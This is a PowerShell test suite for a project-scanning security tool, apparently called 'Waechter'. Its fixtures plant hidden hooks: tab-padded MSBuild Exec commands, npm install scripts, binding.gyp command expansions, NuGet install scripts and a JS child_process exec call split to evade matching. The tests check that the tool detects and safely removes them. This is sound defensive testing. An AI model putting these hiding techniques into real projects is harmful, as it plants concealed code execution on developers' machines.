Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung: Zeile mit U+00A0 am Ende statt der gemeldeten Zeile - Abbruch mit Grund, Datei byte-gleich (XML, JSON, Zeilen)' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $p = Write-TestProjekteMsBuild -Ordner $u.Projekt
        $einst = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\settings.json' -Zeilen @(
            '{'
            '  "terminal.integrated.profiles.windows": {'
            '    "Projekt": { "path": "tools\\start.cmd" }'
            '  },'
            '  "editor.tabSize": 4'
            '}'
        )
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $nbsp = [string][char]0x00A0
        $utf8 = New-Object System.Text.UTF8Encoding($false)
        $faelle = @(
            @{ Name = 'XML ElementEntfernen'; Pfad = $p.Werkzeug; Kategorie = 'MSBuild-Aufgabe'; Modus = 'ElementEntfernen'; Zeile = 6; Erwartet = 'fehler' }
            @{ Name = 'JSON EintragEntfernen'; Pfad = $einst; Kategorie = 'VSCode-Aufgabe'; Modus = 'EintragEntfernen'; Zeile = 4; Erwartet = 'fehler' }
            @{ Name = 'Zeilen ZeilenEntfernen'; Pfad = $start; Kategorie = 'Skriptdatei'; Modus = 'ZeilenEntfernen'; Zeile = 2; Erwartet = 'uebersprungen' }
        )
        foreach ($fall in $faelle) {
            $f = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $fall.Pfad -Kategorie $fall.Kategorie)
            Assert-WaechterGleich $fall.Modus ([string]$f.Aktion.Details.Modus) ($fall.Name + ': Modus')
            $zeilen = [System.Collections.Generic.List[string]]::new()
            $zeilen.AddRange([string[]]([System.IO.File]::ReadAllText($fall.Pfad).Split([string[]]@("`r`n"), [System.StringSplitOptions]::None)))
            $zeilen[$fall.Zeile - 1] = $zeilen[$fall.Zeile - 1] + $nbsp
            [System.IO.File]::WriteAllText($fall.Pfad, [string]::Join("`r`n", $zeilen), $utf8)
            $f.Aktion.Details.DateiHash = Get-WaechterDateiHash -Pfad $fall.Pfad
            $vorher = [System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($fall.Pfad))
            $r = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext -Bestaetigt
            Assert-WaechterGleich $fall.Erwartet $r.Ergebnis ($fall.Name + ': ' + $r.Text)
            Assert-WaechterWahr (-not [string]::IsNullOrWhiteSpace([string]$r.Text)) ($fall.Name + ': Grund angegeben')
            Assert-TestProjekteText $vorher ([System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($fall.Pfad))) ($fall.Name + ': Datei byte-gleich')
            if ($fall.Erwartet -eq 'fehler') { Assert-WaechterWahr ([string]$r.Text).Contains('U+00A0') ($fall.Name + ': Grund nennt den Leerraum: ' + $r.Text) }
        }
        $neu = Invoke-TestProjekteScan -Umgebung $u
        foreach ($fall in @($faelle[0], $faelle[1])) {
            $f = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $neu.Funde -Pfad $fall.Pfad -Kategorie $fall.Kategorie)
            $vorher = [System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($fall.Pfad))
            $r = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $neu.Kontext -Bestaetigt
            Assert-WaechterGleich 'fehler' $r.Ergebnis ($fall.Name + ' (neuer Scan): ' + $r.Text)
            Assert-TestProjekteText $vorher ([System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($fall.Pfad))) ($fall.Name + ' (neuer Scan): Datei byte-gleich')
        }
        $ideo = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Ideo.csproj' -Zeilen @(
            '<Project Sdk="Microsoft.NET.Sdk">'
            '  <Target Name="Nachher" AfterTargets="Build">'
            ('  ' + [char]0x3000 + '  <Exec Command="' + [string]::new([char]9, 40) + $t.StartMinXml + '" />')
            '  </Target>'
            '</Project>'
        )
        $s3 = Invoke-TestProjekteScan -Umgebung $u
        $f3 = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $s3.Funde -Pfad $ideo -Kategorie 'MSBuild-Aufgabe')
        $vorher = [System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($ideo))
        $r3 = Invoke-WaechterProjektBereinigung -Fund $f3 -Kontext $s3.Kontext -Bestaetigt
        Assert-WaechterGleich 'fehler' $r3.Ergebnis ('U+3000 davor: ' + $r3.Text)
        Assert-TestProjekteText $vorher ([System.Convert]::ToBase64String([System.IO.File]::ReadAllBytes($ideo))) 'U+3000 davor: Datei byte-gleich'
        $sauber = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Sauber.csproj' -Zeilen @(
            '<Project Sdk="Microsoft.NET.Sdk">'
            '  <Target Name="Nachher" AfterTargets="Build">'
            ("  `t" + '<Exec Command="' + [string]::new([char]9, 40) + $t.StartMinXml + '" />' + " `t")
            '  </Target>'
            '</Project>'
        )
        $s4 = Invoke-TestProjekteScan -Umgebung $u
        $f4 = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $s4.Funde -Pfad $sauber -Kategorie 'MSBuild-Aufgabe')
        $r4 = Invoke-WaechterProjektBereinigung -Fund $f4 -Kontext $s4.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r4.Ergebnis ('nur ASCII-Leerraum: ' + $r4.Text)
        Assert-TestProjekteText ('<Project Sdk="Microsoft.NET.Sdk">' + "`r`n" + '  <Target Name="Nachher" AfterTargets="Build">' + "`r`n" + '  </Target>' + "`r`n" + '</Project>' + "`r`n") ([System.IO.File]::ReadAllText($sauber)) 'nur ASCII-Leerraum: ganze Zeile entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Projektordner relativ: gegen den aktuellen Ordner ohne Provider; C:x, Env:x und \\ abgelehnt, ~ bleibt Text' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        Push-Location -LiteralPath $u.Projekt
        try {
            $w = Get-ProjektWurzeln -Kontext ([pscustomobject]@{ ProjektPfade = [string[]]@('.') })
            Assert-WaechterGleich 1 $w.Count "'.' ergibt einen Projektordner"
            Assert-TestProjekteText $u.Projekt ([string]$w[0]) "'.' = aktueller Ordner"
            Assert-TestProjekteText ([System.IO.Path]::Combine($u.Projekt, 'unter')) ([string](Get-ProjektRelativPfad -Pfad 'unter')) 'relativ'
            Assert-TestProjekteText ([System.IO.Path]::Combine($u.Projekt, '~')) ([string](Get-ProjektRelativPfad -Pfad '~')) '~ wird nicht zum Benutzerordner'
            Assert-TestProjekteText ([System.IO.Path]::GetPathRoot($u.Projekt) + 'x') ([string](Get-ProjektRelativPfad -Pfad '\x')) 'relativ zur Laufwerkswurzel'
            foreach ($x in @('C:x', 'Env:x', 'Variable:x', '\\server.invalid\x', '//server.invalid/x')) {
                Assert-WaechterWahr ($null -eq (Get-ProjektRelativPfad -Pfad $x)) ('abgelehnt: ' + $x)
            }
        } finally { Pop-Location }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung: Pruefung nach dem Schreiben schlaegt fehl - automatisch aus der Sicherung zurueckgesetzt' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $f = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Skriptdatei')
        $vorher = Get-WaechterDateiHash -Pfad $start
        $null = Set-Item -Path 'function:local:Get-ProjektBereinigungNachpruefung' -Value { param($Plan, $SollHash) return 'simulierter Fehler (Test)' }
        $r = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'fehler' $r.Ergebnis ('Ergebnis: ' + $r.Text)
        Assert-WaechterWahr ([string]$r.Text).Contains('zurueckgesetzt') ('Text: ' + $r.Text)
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $start) 'Datei wieder im Originalzustand'
        Assert-WaechterWahr ([System.IO.File]::Exists([string]$r.Sicherung)) 'Sicherung bleibt erhalten'
        $log = [System.IO.File]::ReadAllText(([System.IO.Path]::Combine($u.Daten, 'Quarantaene\protokoll.log')))
        Assert-WaechterWahr $log.Contains('Bereinigen-Fehler') 'Fehler im Protokoll'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung: Pfad ueber eine Junction wird nicht geaendert, der Scan folgt ihr nicht' -Skript {
    $u = New-TestProjekteUmgebung
    $link = [System.IO.Path]::Combine($u.Wurzel, 'umweg')
    try {
        $t = Get-TestProjekteTeile
        $echt = [System.IO.Path]::Combine($u.Wurzel, 'echt')
        $start = Write-TestProjekteDatei -Ordner $echt -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        try { New-TestProjekteJunction -Link $link -Ziel $echt }
        catch { Skip-WaechterTest ('Junction konnte nicht angelegt werden: ' + $_.Exception.Message) }
        $scan = Invoke-TestProjekteScan -Umgebung $u -Pfad $echt
        $f = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Skriptdatei')
        $f.Aktion.Pfad = [System.IO.Path]::Combine($link, 'start.bat')
        $vorher = Get-WaechterDateiHash -Pfad $start
        $r = Invoke-WaechterProjektBereinigung -Fund $f -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'uebersprungen' $r.Ergebnis ('Junction: ' + $r.Text)
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $start) 'Datei unveraendert'
        $alle = Invoke-TestProjekteScan -Umgebung $u -Pfad $u.Wurzel
        $ueberLink = 0
        foreach ($x in $alle.Funde) { if (([string]$x.Ort).StartsWith($link + '\', [System.StringComparison]::OrdinalIgnoreCase)) { $ueberLink++ } }
        Assert-WaechterGleich 0 $ueberLink 'keine Funde ueber die Junction'
        $null = Get-TestProjekteFund -Funde $alle.Funde -Pfad $start -Kategorie 'Skriptdatei'
    } finally {
        if ([System.IO.Directory]::Exists($link)) { [System.IO.Directory]::Delete($link, $false) }
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

function Remove-TestProjekteExakt {
    param([Parameter(Mandatory = $true)][string]$Pfad)
    $fixtures = ([System.IO.Path]::Combine($script:TestOrdner, 'fixtures')).TrimEnd('\') + '\'
    if (-not $Pfad.StartsWith($fixtures, [System.StringComparison]::OrdinalIgnoreCase)) { throw ('Remove-TestProjekteExakt: verweigert ausserhalb von tests\fixtures: ' + $Pfad) }
    $x = '\\?\' + $Pfad
    if ([System.IO.Directory]::Exists($x)) {
        $stapel = [System.Collections.Generic.Stack[string]]::new()
        $reihe = [System.Collections.Generic.List[string]]::new()
        $stapel.Push($x)
        while ($stapel.Count -gt 0) {
            $d = $stapel.Pop()
            $reihe.Add($d)
            if (([int][System.IO.File]::GetAttributes($d) -band 0x400) -ne 0) { continue }
            foreach ($datei in [System.IO.Directory]::GetFiles($d)) { [System.IO.File]::SetAttributes($datei, [System.IO.FileAttributes]::Normal); [System.IO.File]::Delete($datei) }
            foreach ($o in [System.IO.Directory]::GetDirectories($d)) { $stapel.Push($o) }
        }
        for ($i = $reihe.Count - 1; $i -ge 1; $i--) { [System.IO.Directory]::Delete($reihe[$i], $false) }
    }
    Remove-WaechterTestOrdner -Pfad $Pfad
}

function Invoke-TestProjekteMitLog {
    param([Parameter(Mandatory = $true)][hashtable]$Umgebung, [string]$Pfad, [switch]$Schnell, [psobject]$Kontext)
    $log = [System.Collections.Generic.List[string]]::new()
    $erg = & {
        function Write-WaechterStatus {
            param([Parameter(Position = 0)][AllowEmptyString()][string]$Text, [Parameter(Position = 1)][string]$Typ = 'Info', [Nullable[int]]$Prozent = $null, [switch]$Erzwingen)
            if ([string]::Equals($Typ, 'Info', [System.StringComparison]::Ordinal) -or [string]::Equals($Typ, 'Warnung', [System.StringComparison]::Ordinal)) { $log.Add($Typ + ': ' + $Text) }
        }
        Invoke-TestProjekteScan -Umgebung $Umgebung -Pfad $Pfad -Schnell:$Schnell -Kontext $Kontext
    }
    $erg.Log = $log
    return $erg
}

function Test-TestProjekteLog {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Log, [Parameter(Mandatory = $true)][string]$Teil)
    foreach ($z in $Log) { if (([string]$z).IndexOf($Teil, [System.StringComparison]::Ordinal) -ge 0) { return $true } }
    return $false
}

function Get-TestProjekteJsKind {
    $t = Get-TestProjekteTeile
    return [string[]]@(("const k = require('" + (Join-WaechterTestText @('child_', 'process')) + "');"), ("k.ex" + "ec('" + $t.Versteckt + "');"))
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Referenzen: Cache-Eintrag beim Start leer angelegt, danach Dateinamen aus Build-Befehlen, Paket-Skripten und Code' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $k0 = New-TestProjekteKontext -Umgebung $u -Pfad ([System.IO.Path]::Combine($u.Wurzel, 'gibt-es-nicht'))
        $null = Invoke-WaechterProjekte -Kontext $k0
        $leer = $k0.Cache['Projekte.Referenzen']
        Assert-WaechterWahr ($leer -is [System.Collections.Generic.HashSet[string]]) 'Eintrag ist ein HashSet[string]'
        Assert-WaechterGleich 0 $leer.Count 'ohne Projektwurzel leer'
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App.vcxproj' -Zeilen @(
            '<?xml version="1.0" encoding="utf-8"?>'
            '<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">'
            '  <ItemDefinitionGroup>'
            '    <PostBuildEvent>'
            '      <Command>copy /y "$(ProjectDir)daten\Werte.DAT" "$(OutDir)"</Command>'
            '    </PostBuildEvent>'
            '  </ItemDefinitionGroup>'
            '</Project>'
        )
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'package.json' -Zeilen @('{', '  "name": "r",', '  "scripts": { "postinstall": "node lib/setup.js" }', '}')
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'lib')) -Name 'setup.js' -Zeilen @("const h = require('./helfer.js');", 'console.log(h);')
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'lib')) -Name 'helfer.js' -Zeilen @('module.exports = 1;')
        $k = New-TestProjekteKontext -Umgebung $u
        $scan = Invoke-TestProjekteScan -Umgebung $u -Kontext $k
        $ref = $k.Cache['Projekte.Referenzen']
        Assert-WaechterWahr ($ref -is [System.Collections.Generic.HashSet[string]]) 'Eintrag nach dem Lauf'
        $inhalt = [System.Collections.Generic.List[string]]::new()
        foreach ($e in $ref) { $inhalt.Add($e) }
        foreach ($n in @('werte.dat', 'SETUP.JS', 'Helfer.js')) { Assert-WaechterWahr $ref.Contains($n) ('Referenz ' + $n + ' (ohne Gross-/Kleinschreibung). Inhalt: ' + ($inhalt -join ', ')) }
        foreach ($e in $inhalt) { Assert-WaechterWahr ($e.IndexOf([char]'\') -lt 0 -and $e.IndexOf([char]'/') -lt 0) ('nur Dateinamen, kein Pfad: ' + $e) }
        Assert-WaechterFalsch $ref.Contains(('werte' + [char]0x00AD + '.dat')) 'ordinal: ein unsichtbares Zeichen zaehlt mit'
        Assert-WaechterGleich 0 $scan.Funde.Count ('harmloses Projekt ohne Fund: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Mehrdeutige Namen: nie geoeffnet, Fund Hoch mit Grund und ExaktPfad, Verweise darauf Hoch, eindeutige Nachbarn normal geprueft' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $o = [System.StringComparison]::Ordinal
        $nb = [string][char]0xA0
        $nel = [string][char]0x85
        $x = '\\?\' + $u.Projekt
        $upd = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'upd.exe' -Bytes (Get-TestProjektePeBytes)
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name 't.txt' -Zeilen @('Write-Output test ohne')
        $f = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'src')) -Name 'f.ps1' -Zeilen @($t.Versteckt)
        $dateiNamen = @(('upd.exe' + $nb), ('upd.exe' + $nel), 'upd.exe.', 'upd.exe ', ('t.txt' + $nb + '.'), ('t.txt' + $nb + ' .'))
        foreach ($n in $dateiNamen) { [System.IO.File]::WriteAllText($x + '\' + $n, ('@echo off' + "`r`n" + $t.Versteckt)) }
        [void][System.IO.Directory]::CreateDirectory($x + '\src.')
        [System.IO.File]::WriteAllText($x + '\src.\g.ps1', $t.Versteckt)
        [void][System.IO.Directory]::CreateDirectory($x + '\lib' + $nb)
        [System.IO.File]::WriteAllText($x + '\lib' + $nb + '\h.ps1', $t.Versteckt)
        $paket = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'package.json' -Zeilen @('{', '  "name": "m",', '  "scripts": { "postinstall": "node setup.js." }', '}')
        $vcx = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'App.vcxproj' -Zeilen @(
            '<?xml version="1.0" encoding="utf-8"?>'
            '<Project xmlns="http://schemas.microsoft.com/developer/msbuild/2003">'
            '  <ItemDefinitionGroup>'
            '    <PreBuildEvent>'
            ('      <Command>call "$(ProjectDir)werkzeug.bat' + $nb + '"</Command>')
            '    </PreBuildEvent>'
            '  </ItemDefinitionGroup>'
            '</Project>'
        )
        $zugriffe = [System.Collections.Generic.List[string]]::new()
        $origA = ${function:Get-WaechterPfadAttribute}
        $origL = ${function:Get-WaechterLinkDaten}
        $origH = ${function:Get-WaechterDateiHash}
        $scan = & {
            function Get-WaechterPfadAttribute { param([string]$Pfad) $zugriffe.Add($Pfad); & $origA -Pfad $Pfad }
            function Get-WaechterLinkDaten { param([string]$Pfad) $zugriffe.Add($Pfad); & $origL -Pfad $Pfad }
            function Get-WaechterDateiHash { param([string]$Pfad) $zugriffe.Add($Pfad); & $origH -Pfad $Pfad }
            Invoke-TestProjekteScan -Umgebung $u
        }
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $mehrdeutig = [System.Collections.Generic.List[string]]::new()
        foreach ($n in $dateiNamen) { $mehrdeutig.Add($u.Projekt + '\' + $n) }
        $mehrdeutig.Add($u.Projekt + '\src.')
        $mehrdeutig.Add($u.Projekt + '\lib' + $nb)
        foreach ($p in $mehrdeutig) {
            $name = 'Eintrag [' + (ConvertTo-WaechterAnzeigeText ($p.Substring($u.Projekt.Length + 1))) + ']'
            $alle = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $p
            Assert-WaechterGleich 1 $alle.Count ($name + ': genau ein Fund (der Name, kein Inhalt). Alle: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
            $m = $alle[0]
            Assert-WaechterGleichExakt 'Dateiname' $m.Kategorie ($name + ': Kategorie')
            Assert-WaechterGleichExakt 'Hoch' $m.Schwere ($name + ': mindestens Hoch')
            Assert-WaechterEnthaelt $m.Indikatoren 'mehrdeutiger-name' ($name + ': Indikator')
            Assert-WaechterGleichExakt ('\\?\' + $p) ([string]$m.Daten.ExaktPfad) ($name + ': ExaktPfad')
            $g = [string]$m.Daten.Grund
            Assert-WaechterWahr ($g.StartsWith($script:WaechterNichtPruefbarGrund, $o) -and $g.IndexOf('U+', $o) -ge 0) ($name + ': Grund mit U+XXXX: ' + $g)
            Assert-WaechterWahr ($g.IndexOfAny($script:WaechterNetEndZeichen) -lt 0) ($name + ': Zeichen nie roh im Grund')
            Assert-WaechterWahr (([string]$m.Beschreibung).IndexOf('U+', $o) -ge 0) ($name + ': Grund steht in der Beschreibung')
            Assert-WaechterWahr ($null -eq $m.Aktion -or [string]::Equals([string]$m.Aktion.Typ, 'Keine', $o)) ($name + ': ohne Aktion (nicht geoeffnet): ' + [string]$m.Aktion.Typ)
            foreach ($z in $zugriffe) {
                Assert-WaechterFalsch ([string]::Equals($z, $p, $o) -or [string]::Equals($z, ('\\?\' + $p), $o) -or $z.StartsWith($p + '\', $o) -or $z.StartsWith('\\?\' + $p + '\', $o)) ($name + ': kein Datei-Helfer bekommt den Pfad: ' + (ConvertTo-WaechterAnzeigeText $z))
            }
        }
        foreach ($y in $scan.Funde) {
            $ort = [string]$y.Ort
            Assert-WaechterFalsch ($ort.StartsWith($u.Projekt + '\src.\', $o) -or $ort.StartsWith($u.Projekt + '\lib' + $nb + '\', $o)) ('mehrdeutige Ordner nicht durchsucht: ' + (ConvertTo-WaechterAnzeigeText $ort))
        }
        $null = Get-TestProjekteFund -Funde $scan.Funde -Pfad $f -Kategorie 'Skriptdatei'
        $null = Get-TestProjekteFund -Funde $scan.Funde -Pfad $upd -Kategorie 'Binaerdatei'
        $vp = Get-TestProjekteFund -Funde $scan.Funde -Pfad $paket -Kategorie 'Dateiname'
        Assert-WaechterGleichExakt 'Hoch' $vp.Schwere 'Paket-Skript startet setup.js. (Hoch)'
        Assert-WaechterEnthaelt $vp.Indikatoren 'verweis-mehrdeutig' 'Indikator Verweis'
        Assert-WaechterEnthaelt $vp.Indikatoren 'mehrdeutiger-name' 'Indikator mehrdeutiger-name auch beim Verweis'
        Assert-WaechterGleich 3 $vp.Zeile 'Zeile des Paket-Skripts'
        $vb = Get-TestProjekteFund -Funde $scan.Funde -Pfad $vcx -Kategorie 'Dateiname'
        Assert-WaechterGleichExakt 'Hoch' $vb.Schwere 'Build-Ereignis ruft werkzeug.bat + U+00A0 (Hoch)'
        Assert-WaechterGleich 5 $vb.Zeile 'Zeile des Build-Ereignisses'
        Assert-WaechterWahr ([string]$vb.Daten.Grund).Contains('U+00A0') ('Grund nennt U+00A0: ' + $vb.Daten.Grund)
    } finally { Remove-TestProjekteExakt -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Doppelmeldung: mehrdeutiger Name und eindeutiger Nachbar werden beide gemeldet, Registrierung in beiden Reihenfolgen' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $x = '\\?\' + $u.Projekt
        $nachbar = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'upd.exe' -Bytes (Get-TestProjektePeBytes)
        $mehrdeutig = [System.Collections.Generic.List[string]]::new()
        foreach ($ende in @(' ', '.', [string][char]0xA0)) {
            [System.IO.File]::WriteAllBytes(($x + '\upd.exe' + $ende), (Get-TestProjektePeBytes))
            $mehrdeutig.Add($u.Projekt + '\upd.exe' + $ende)
        }
        $zaehle = {
            param([object]$Funde, [string]$Pfad, [string]$Kategorie)
            $alle = Get-TestProjekteFunde -Funde $Funde -Pfad $Pfad
            $passend = 0
            foreach ($f in $alle) { if ([string]::Equals([string]$f.Kategorie, $Kategorie, [System.StringComparison]::Ordinal)) { $passend++ } }
            return @{ Alle = $alle.Count; Passend = $passend }
        }
        $s1 = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $s1.Funde
        $z = & $zaehle $s1.Funde $nachbar 'Binaerdatei'
        Assert-WaechterWahr ($z.Alle -eq 1 -and $z.Passend -eq 1) ('Nachbar genau einmal gemeldet. Alle: ' + (Get-TestProjekteUebersicht -Funde $s1.Funde))
        foreach ($p in $mehrdeutig) {
            $name = '[' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p))) + ']'
            $z = & $zaehle $s1.Funde $p 'Dateiname'
            Assert-WaechterWahr ($z.Alle -eq 1 -and $z.Passend -eq 1) ($name + ': genau ein Namensfund neben dem Nachbarn. Alle: ' + (Get-TestProjekteUebersicht -Funde $s1.Funde))
            $fn = @(Get-TestProjekteFunde -Funde $s1.Funde -Pfad $p)[0]
            Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $s1.Kontext -Art Datei -Schluessel $p -Schwere ([string]$fn.Schwere)) ($name + ': mit seiner Schwere registriert')
        }
        $fn = @(Get-TestProjekteFunde -Funde $s1.Funde -Pfad $nachbar)[0]
        Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $s1.Kontext -Art Datei -Schluessel $nachbar -Schwere ([string]$fn.Schwere)) 'Nachbar mit seiner Schwere registriert'
        $k2 = New-TestProjekteKontext -Umgebung $u
        for ($i = 0; $i -lt $mehrdeutig.Count; $i++) {
            $schluessel = $mehrdeutig[$i]; if ($i -eq 1) { $schluessel = '\\?\' + $schluessel }
            Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $schluessel -Schwere 'Kritisch') ('zuerst registriert: ' + (ConvertTo-WaechterAnzeigeText $schluessel))
        }
        Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $nachbar -Schwere 'Info') 'Nachbar ist damit nicht gemeldet'
        $s2 = Invoke-TestProjekteScan -Umgebung $u -Kontext $k2
        $z = & $zaehle $s2.Funde $nachbar 'Binaerdatei'
        Assert-WaechterWahr ($z.Alle -eq 1 -and $z.Passend -eq 1) ('Nachbar trotz gemeldeter mehrdeutiger Namen gemeldet. Alle: ' + (Get-TestProjekteUebersicht -Funde $s2.Funde))
        foreach ($p in $mehrdeutig) {
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s2.Funde -Pfad $p).Count ('[' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p))) + ']: schon gemeldet, kein zweiter Fund')
        }
        $k3 = New-TestProjekteKontext -Umgebung $u
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k3 -Art Datei -Schluessel $nachbar -Schwere 'Kritisch') 'Nachbar zuerst registriert'
        foreach ($p in $mehrdeutig) { Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k3 -Art Datei -Schluessel $p -Schwere 'Info') ('[' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p))) + ']: ist damit nicht gemeldet') }
        $s3 = Invoke-TestProjekteScan -Umgebung $u -Kontext $k3
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s3.Funde -Pfad $nachbar).Count 'Nachbar schon gemeldet, kein zweiter Fund'
        foreach ($p in $mehrdeutig) {
            $z = & $zaehle $s3.Funde $p 'Dateiname'
            Assert-WaechterWahr ($z.Alle -eq 1 -and $z.Passend -eq 1) ('[' + (ConvertTo-WaechterAnzeigeText ([System.IO.Path]::GetFileName($p))) + ']: trotz gemeldetem Nachbarn gemeldet. Alle: ' + (Get-TestProjekteUebersicht -Funde $s3.Funde))
        }
    } finally { Remove-TestProjekteExakt -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Massenordner und -Schnell: Paket-Skripte samt aufgerufener Dateien, verschachtelt und @scope, binding.gyp, NuGet, Build-Ausgaben, Grenze bei Binaerdateien' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $nm = [System.IO.Path]::Combine($u.Projekt, 'node_modules')
        $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, 'paket-a')) -Name 'package.json' -Zeilen @('{', '  "name": "paket-a",', '  "scripts": { "postinstall": "node lib/setup.js" }', '}')
        $setup = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, 'paket-a\lib')) -Name 'setup.js' -Zeilen (Get-TestProjekteJsKind)
        $frei = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, 'paket-a\lib')) -Name 'nicht-aufgerufen.js' -Zeilen (Get-TestProjekteJsKind)
        $b = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, 'paket-a\node_modules\paket-b')) -Name 'package.json' -Zeilen @('{', '  "name": "paket-b",', ('  "scripts": { "install": "' + $t.NodeKindJson + '" }'), '}')
        $c = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, '@firma\paket-c')) -Name 'package.json' -Zeilen @('{', '  "name": "@firma/paket-c",', ('  "scripts": { "preinstall": "' + $t.NodeKindJson + '" }'), '}')
        $gyp = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($nm, 'paket-d')) -Name 'binding.gyp' -Zeilen @("{ 'targets': [ { 'target_name': 'd',", ('  "sources": [ "<!(' + $t.NodeKindJson + ')" ] } ] }'))
        $pk = [System.IO.Path]::Combine($u.Projekt, 'packages\werkzeug.1.0.0')
        $null = Write-TestProjekteDatei -Ordner $pk -Name 'werkzeug.nuspec' -Zeilen @('<?xml version="1.0"?>', '<package><metadata><id>werkzeug</id><version>1.0.0</version></metadata></package>')
        $targets = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($pk, 'buildTransitive')) -Name 'werkzeug.targets' -Zeilen @('<Project>', '  <Target Name="Vorher" BeforeTargets="Build">', ('    <Exec Command="' + $t.VersteckXml + '" />'), '  </Target>', '</Project>')
        $install = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($pk, 'tools')) -Name 'install.ps1' -Zeilen @('param($installPath)', $t.Versteckt)
        $binSkript = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'bin\Debug')) -Name 'nachher.bat' -Zeilen @('@echo off', $t.Versteckt)
        $props = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'obj')) -Name 'App.csproj.nuget.g.props' -Zeilen @('<Project>', '  <Target Name="X" BeforeTargets="Build">', ('    <Exec Command="' + $t.VersteckXml + '" />'), '  </Target>', '</Project>')
